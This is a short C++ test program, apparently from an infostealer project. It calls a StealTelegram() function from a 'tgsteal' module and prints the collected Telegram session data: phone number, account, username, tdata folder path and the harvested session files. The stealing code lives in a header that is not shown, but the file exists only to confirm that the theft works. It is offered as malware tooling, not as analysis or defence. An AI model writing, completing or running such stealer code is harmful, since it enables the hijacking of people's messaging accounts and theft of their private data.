#include <iostream>
#include <windows.h>
#include "../src/modules/tgsteal.h"

int main() {
    SetConsoleOutputCP(CP_UTF8);
    TgOut tg = StealTelegram();
    std::cout << tg.summary << "\n";
    std::cout << "found=" << tg.found << " nfiles=" << tg.nfiles << "\n";
    std::cout << "phone=[" << tg.phone << "]\n";
    std::cout << "account=[" << tg.account << "]\n";
    std::cout << "username=[" << tg.username << "]\n";
    std::cout << "path=[" << tg.tdataPath << "]\n";
    for (auto& f : tg.files) {
        std::cout << " f: " << f.rel << " " << f.data.size() << "\n";
    }
    return 0;
}
